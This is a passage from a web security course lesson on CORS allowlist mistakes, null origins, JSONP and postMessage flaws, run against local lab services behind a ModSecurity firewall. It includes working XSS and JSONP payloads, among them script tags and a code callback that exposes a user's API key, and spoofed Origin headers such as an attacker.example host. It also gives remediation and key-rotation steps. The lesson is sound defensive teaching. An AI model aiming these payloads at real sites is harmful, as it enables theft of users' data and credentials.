# Write waf-test.sh: this lesson's requests to the firewall's port
cat > waf-test.sh <<'SH'
. ./lab.sh
W=http://127.0.0.1:21150/records
J=waf/cookies.txt
t() { call -o /dev/null -w "%{http_code} $1\n" "${@:2}"; }
cors() { h=$(call -o /dev/null -w '%{http_code}' -D waf/h.txt "${@:2}"); a=$(grep -i '^access-control-allow-origin' waf/h.txt | tr -d '\r'); echo "$h $1 ${a:-(no Access-Control-Allow-Origin)}"; }
t 'sign in' -c $J "$W/login"
cors 'record 7, Origin wiki:' -b $J -H 'Origin: http://127.0.0.1:21158' "$W/api/records/7"
cors 'inventory, Origin null:' -H 'Origin: null' "$W/api/internal"
t 'JSONP, callback=steal' -b $J -H 'Sec-Fetch-Dest: script' "$W/api/me.js?callback=steal"
t 'JSONP, callback=document.title=JSON.stringify' -b $J "$W/api/me.js?callback=document.title=JSON.stringify"
t 'help, lowercase script' -b $J "$W/help?q=$(enc '<script>document.title="lower"</script>')"
t 'help, uppercase script' -b $J "$W/help?q=$(enc '<SCRIPT>document.title="upper"</SCRIPT>')"
t 'help, script src JSONP' -b $J "$W/help?q=$(enc '<SCRIPT src="/api/me.js?callback=document.title=JSON.stringify"></SCRIPT>')"
t 'widget page' -b $J "$W/widget"
SH
# Start the found service on 21151 in the background
python3 records_app.py found 21151 & APP=$!
# Start Apache as your account with that configuration
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k start
# Wait until both answer
wait_port 21151; wait_port 21150
# Send the requests through the firewall
bash waf-test.sh
# Stop Apache, then the service, and wait for it to exit
/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $APP; wait 2>/dev/null
# Summarize the audit log, leaving out the numeric-host warning and the two score totals
echo '--- audit log:'; python3 waflog.py waf/audit.log
```

```text
200 sign in
200 record 7, Origin wiki: Access-Control-Allow-Origin: http://127.0.0.1:21158
200 inventory, Origin null: Access-Control-Allow-Origin: null
200 JSONP, callback=steal
200 JSONP, callback=document.title=JSON.stringify
403 help, lowercase script
403 help, uppercase script
403 help, script src JSONP
200 widget page
--- audit log:
GET /records/login HTTP/1.1 -> 200
GET /records/api/records/7 HTTP/1.1 -> 200
GET /records/api/internal HTTP/1.1 -> 200
GET /records/api/me.js?callback=steal HTTP/1.1 -> 200
GET /records/api/me.js?callback=document.title=JSON.stringify HTTP/1.1 -> 200
GET /records/help?q=%3Cscript%3Edocument.title%3D%22lower%22%3C%2Fscript%3E HT -> 403
    941100 XSS Attack Detected via libinjection
    941110 XSS Filter - Category 1: Script Tag Vector
    941160 NoScript XSS InjectionChecker: HTML Injection
GET /records/help?q=%3CSCRIPT%3Edocument.title%3D%22upper%22%3C%2FSCRIPT%3E HT -> 403
    941100 XSS Attack Detected via libinjection
    941110 XSS Filter - Category 1: Script Tag Vector
    941160 NoScript XSS InjectionChecker: HTML Injection
GET /records/help?q=%3CSCRIPT%20src%3D%22%2Fapi%2Fme.js%3Fcallback%3Ddocument. -> 403
    941100 XSS Attack Detected via libinjection
    941110 XSS Filter - Category 1: Script Tag Vector
    941160 NoScript XSS InjectionChecker: HTML Injection
GET /records/widget HTTP/1.1 -> 200
```

The firewall blocked the three help-page searches, and rules 941100, 941110 and 941160 named each one as cross-site scripting, including the uppercase tag and the JSONP script that got past the service's own filter. Markup in a parameter is what its XSS rules are written for. Everything else passed. The two CORS reads came back with `Access-Control-Allow-Origin` naming the wiki and `null`: the requests are ordinary, and the dangerous part is the service's answer, which the rules don't judge. The JSONP route passed with a callback that is code, `document.title=JSON.stringify`, because nothing in it looks like an attack. And the widget's page load is all of the `postMessage` attack that ever crossed the network.

So the firewall caught the one attack that puts markup in a request, and the encoding fix covers it anyway. For the CORS mistakes, the JSONP route and the message listener, the fix is in the service's code and its log, or nowhere.

### After the fix: replace what was read

The fixed service closes the holes, but it can't take back what other pages already read. In this lesson that happened four times to Dana's `api_key`: the wiki through CORS, the wiki again through JSONP, the help page through its injected script, and the attacker's page through `postMessage`. A key that another page has read is a leaked key, and it works from anywhere until someone replaces it. So the repair has four more steps.

1. **Save the service's log, then replace the key.** Issue a new one, switch off the old one, and check that the old one is refused. Dana's session cookie is a different matter: it's `HttpOnly`, so none of these scripts could read it, but ending her sessions costs her one sign-in and ends any page still using them.
2. **Search the old log for earlier reads.** Look for an API answer allowed to an origin other than the dashboard, for `dest=script` on an API route, for markup in the help page's `q`, for a `same-origin` read of `/api/records/7`, which no page of the service makes, and for a widget opened from `cross-site` followed by `GET /x`. A hit on a record with a user name tells you whose data and key went out.
3. **Look for use of the old key**, from the first read until you switched it off, in the log of every service that accepts it.
4. **Clean up the page that read it.** The wiki ran a script that took the record twice. Find out who put it there, remove it, check what else it read, and check that the wiki no longer asks for the record.

Know what an empty search means. The `postMessage` read names no other origin, and another attacker's markup wouldn't have to ask for `/x`. If the log doesn't reach back to the day the hole was opened, you can't say the key wasn't read. Replace every key the route could have sent.

### Check your understanding

7. The widget ignored every message containing `<script`. Why did that do nothing for its safety?
8. The service's log never showed the attacking message. What did it show that a defender could use, and why must Dana's `api_key` be replaced even if the log shows no read by another origin?
9. Which of this lesson's attacks could the firewall see, and which could it not see at all?

## Common mistakes

**Matching origins by prefix, suffix or substring.** "Starts with our host" trusted every page on it. Compare the whole origin with an exact list.

**Allowing `null` for testing.** Any page can make a `null` origin with a sandboxed frame. Never allow it in `Access-Control-Allow-Origin`.

**Leaving JSONP routes in place.** A JSONP route ignores CORS, and it hands an attacker a script on your origin that an allowlist-based policy will run. Remove it once CORS replaces it.

**Filtering for `<script>`.** HTML ignores case, `innerHTML` never runs script elements anyway, and event handlers need no script tag. Encode output, or write text with `textContent`.

**Listening for messages without checking `origin`.** Any window that can reach yours can post to it. Check the sender's exact origin, then treat the data as data.

## Try it

This exercise takes about 25 minutes. Work in `~/m21lab/xorigin` for every part; all parts need the files from the first worked example (`ls records_app.py pages.py browse.py reclog.py lab.sh` must list all five; if not, rerun that block). Part 2 also needs `cors.log`, the copy that example saved. Nothing here needs sudo or the network. If a block prints `port 21151 not ready` (or another port), or a service reports `Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f records_app.py` and `pkill -f pages.py` and run the block again.

**Part 1: What the prefix would also trust**

Purpose: see the CORS decision without a browser, and what else the prefix lets in.

Do: ask the found and fixed services for Dana's record with three made-up `Origin` values and print the header each sends back. `curl` ignores CORS, so this shows only the service's decision.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/xorigin && . ./lab.sh
# Start the found service on 21151 and the fixed one on 21153 in the background
python3 records_app.py found 21151 & F=$!; python3 records_app.py fixed 21153 & X=$!
# Wait until both answer
wait_port 21151; wait_port 21153
# For each service and Origin, print the Access-Control-Allow-Origin header it returns, or "none"
for port in 21151 21153; do for o in http://127.0.0.1:21152 http://127.0.0.1:8080 http://127.0.0.1.attacker.example; do a=$(call -o /dev/null -D - -H "Origin: $o" http://127.0.0.1:$port/api/internal | grep -i '^access-control-allow-origin' | tr -d '\r' | cut -d' ' -f2); echo "$port $o -> ${a:-none}"; done; done
# Stop both and wait for them to exit
kill $F $X; wait 2>/dev/null
```

```text
21151 http://127.0.0.1:21152 -> http://127.0.0.1:21152
21151 http://127.0.0.1:8080 -> http://127.0.0.1:8080
21151 http://127.0.0.1.attacker.example -> http://127.0.0.1.attacker.example
21153 http://127.0.0.1:21152 -> http://127.0.0.1:21152
21153 http://127.0.0.1:8080 -> none
21153 http://127.0.0.1.attacker.example -> none
```

Expected: the found service allows all three and the fixed one only the dashboard. Why does the prefix test accept `http://127.0.0.1.attacker.example`, which isn't on `127.0.0.1` at all?

**Part 2: An alert on the CORS decisions**

Purpose: turn the service's log into a check that a reviewer could run every day.

Do: list every API answer in the first example's log that let an origin other than the dashboard read it.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/xorigin
# Print each logged answer whose Access-Control-Allow-Origin was set to something other than the dashboard
python3 -c "import json; [print(e['path'], e['status'], 'origin', e['origin'], 'allowed', e['acao']) for e in map(json.loads, open('cors.log')) if e['acao'] and e['acao'] != 'http://127.0.0.1:21152']"
```

```text
/api/records/7 200 origin http://127.0.0.1:21158 allowed http://127.0.0.1:21158
/api/internal 200 origin null allowed null
```

Expected: two lines, the wiki and `null`. Which of these two origins, the wiki or `null`, would you treat as urgent, what does each tell you to change, and what has to be replaced?

**Part 3: Which layer stopped what**

Purpose: put the lesson's attacks against the fixes in one view.

Do: make a table with one row per attack (the wiki reading record 7, the `null` frame reading the inventory, the wiki's JSONP page, the JSONP search on the help page, the `postMessage` from the attacker's pop-up). Columns: worked against the found service (yes or no); the fix that stopped it; what the service's log shows; what the firewall did; what must be replaced after the fix.

## Summary

- CORS lets a server name the other origins that may read its answers. An allowlist that matches by prefix, suffix or substring trusts more origins than anyone listed.
- `Access-Control-Allow-Origin: null` lets any page read: a sandboxed frame gives any page a `null` origin.
- CORS decides who may read, never who may ask. The server still answers every request, so data needs its own access control.
- JSONP reads across origins through a script element and ignores CORS. Any page can call the route with the user's cookies, wherever the browser sends them.
- A JSONP route is a script on your origin whose text the request controls, so it gets an injected `<script src>` past `script-src 'self'`. Remove the route, and use nonce- or hash-based policies.
- Filtering for `<script>` fails: tag names ignore case, `innerHTML` doesn't run script elements, and event handlers need no script tag. Encode output or use `textContent`.
- Closing the hole doesn't take back what was read. Replace every key the route sent, search the old log for earlier reads, and stop sending keys a page doesn't need.
- A `postMessage` listener must check the sender's exact origin and treat the data as text. The message itself never reaches the server or the firewall; only its side effects, such as a stray `GET /x`, do.

### Key terms

- **Null origin:** The value `null` that a browser sends in the `Origin` header for a document with an opaque origin, such as a sandboxed frame or a `data:` or `file:` document.
- **JSONP:** An old way to read data across origins: a page includes an API route as a script, and the route answers with JavaScript that calls a function named in the request, passing it the data.
- **postMessage:** A browser method that lets a script in one window send data to another window it has a reference to, even across origins; the receiver gets a `message` event with the data and the sender's origin.
- **DOM-based XSS:** Cross-site scripting where the attacker's input reaches a dangerous sink in the page's own JavaScript, such as `innerHTML`, without the server putting it in a response.

## Check your answers

1. **The wiki on port 21158.** Its origin starts with `http://127.0.0.1`, so the service named it in `Access-Control-Allow-Origin`. The wiki is on the same site as the service, so `SameSite=Lax` sent Dana's cookie with its `fetch`, and the answer was her real record.
2. **Because any page can make one.** A sandboxed frame, a `data:` document or a `file:` document has an opaque origin that is sent as `null`. Allowing `null` doesn't mean "only local testing"; it means any page that puts its script in a sandboxed frame.
3. **The browser refused it.** The service answered without `Access-Control-Allow-Origin`, so Firefox withheld the response from the wiki's script. The request still reached the service and was answered, which is why the data also needs access control.
4. **Through a script element, which CORS doesn't govern.** The wiki included `/api/me.js?callback=steal` as a script. The browser ran it with Dana's cookie, and the script called the wiki's own `steal` function with the data.
5. **Content Security Policy.** `script-src 'self'` blocks inline script. The third search loaded a script from the service's own origin, which `'self'` allows, and the JSONP route let the attacker write that script's text.
6. **Removing it closes the route completely.** A callback check has to be right forever, and the route would still hand Dana's data to any page that names a valid function. The dashboard no longer needs it, so there's nothing to keep.
7. **Script elements weren't the danger.** `innerHTML` doesn't run them, and markup such as `<img onerror>` runs code without the word `script`. Filtering one word blocked nothing that mattered.
8. **The side effects.** There are three: the widget opened from `cross-site`; a `GET` from the widget itself for `/x`, a path no page links to; and then a same-origin API read. The stray image request is the trace of the injected markup. **The key must be replaced because a repair works only from now on.** Other pages may have read it before, and it works until someone switches it off. The log can't prove the opposite: the `postMessage` read names no other origin, and older entries may be gone.
9. **The firewall saw only the help page's markup.** The JSONP requests, the CORS reads with an `Origin` header and the widget's page load look ordinary, and the message was never sent over the network at all.

**Try it answers.**

1. The real run printed the three origins allowed by the found service and only `http://127.0.0.1:21152` by the fixed one. **`http://127.0.0.1.attacker.example` starts with the text `http://127.0.0.1`, and a prefix test reads only text.** It's a different host, in a domain an attacker can register, and the exact match refuses it.
2. The real run printed two lines: `/api/records/7` for `http://127.0.0.1:21158` and `/api/internal` for `null`. **Both are urgent and both point to the same fix, an exact allowlist.** The first gave Dana's record and key to another page with her session. The second gave the internal inventory to any page at all, which also says the inventory needs a sign-in of its own. **Dana's key has to be replaced**, because that answer carried it. The inventory holds no secret to replace, but its host names are known outside now.
3. **A model table.** The wiki's CORS read: yes; fixed by the exact allowlist; log shows `allowed=http://127.0.0.1:21158`; firewall passed it. The `null` read: yes, with no cookie needed; fixed by the exact allowlist; log shows `origin=null allowed=null`; firewall passed it. The wiki's JSONP page: yes; fixed by removing the route; log shows `dest=script` from `same-site`; firewall passed it. The JSONP search: yes; fixed by output encoding and the removed route; log shows the markup in `q` and a same-origin script request for the route; firewall blocked it. The `postMessage`: yes, from another site; fixed by the origin check and `textContent`; log shows the widget opened from `cross-site`, `GET /x` and a same-origin API read; the firewall never saw the message. What must be replaced: Dana's `api_key` in every row that read record 7, which is all but the `null` row. That row gave away host names, which can't be replaced, so the inventory gets a sign-in.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- NIST National Vulnerability Database, [CVE-2025-34291](https://nvd.nist.gov/vuln/detail/CVE-2025-34291), read through the NVD API on December 3, 2026 (Langflow up to 1.6.9: permissive CORS with credentials and a `SameSite=None` refresh token cookie, NVD score 8.8), and CISA's [Known Exploited Vulnerabilities catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) (JSON feed version 2026.12.03: added May 21, 2026).
- MDN Web Docs: [Access-Control-Allow-Origin](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Allow-Origin) (avoid `null`, `Vary: Origin`), [Window.postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) (check `origin`, exact `targetOrigin`), [Element.innerHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML) (script elements don't run, `onerror` does, `textContent`), [the iframe element](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe) (`sandbox` and its special origin) and [State Partitioning](https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/State_Partitioning) (Firefox 103 and later).
- OWASP, [HTML5 Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html) (web messaging: exact origin checks, data as data, no `innerHTML`; CORS on chosen URLs only) and [A01:2025 Broken Access Control](https://top10.owasp.org/2025/A01_2025-Broken_Access_Control/) (CORS misconfiguration).
- web.dev, [Mitigate cross-site scripting with a strict Content Security Policy](https://web.dev/articles/strict-csp): allowlist policies can be bypassed; nonces or hashes instead.
- MITRE CWE: [CWE-942](https://cwe.mitre.org/data/definitions/942.html) Permissive Cross-domain Security Policy with Untrusted Domains and [CWE-346](https://cwe.mitre.org/data/definitions/346.html) Origin Validation Error.
- Firefox ESR 153.6.0esr, geckodriver 0.37.1 and Selenium 4.52.0, run on December 3, 2026: every read, block, cookie and message result shown. Run again on January 1, 2027 with Firefox 153.9.0esr after the fixed service stopped sending the key: same results, and the dashboard's read no longer holds it. Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3: the rule IDs and messages shown.

---

Previous: [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14)

[Module 21 overview](00_Module_overview.md)

Next: [OAuth flaws and subdomain takeover](21-16_oauth-flaws-and-subdomain-takeover.md) (Lesson 21.16)
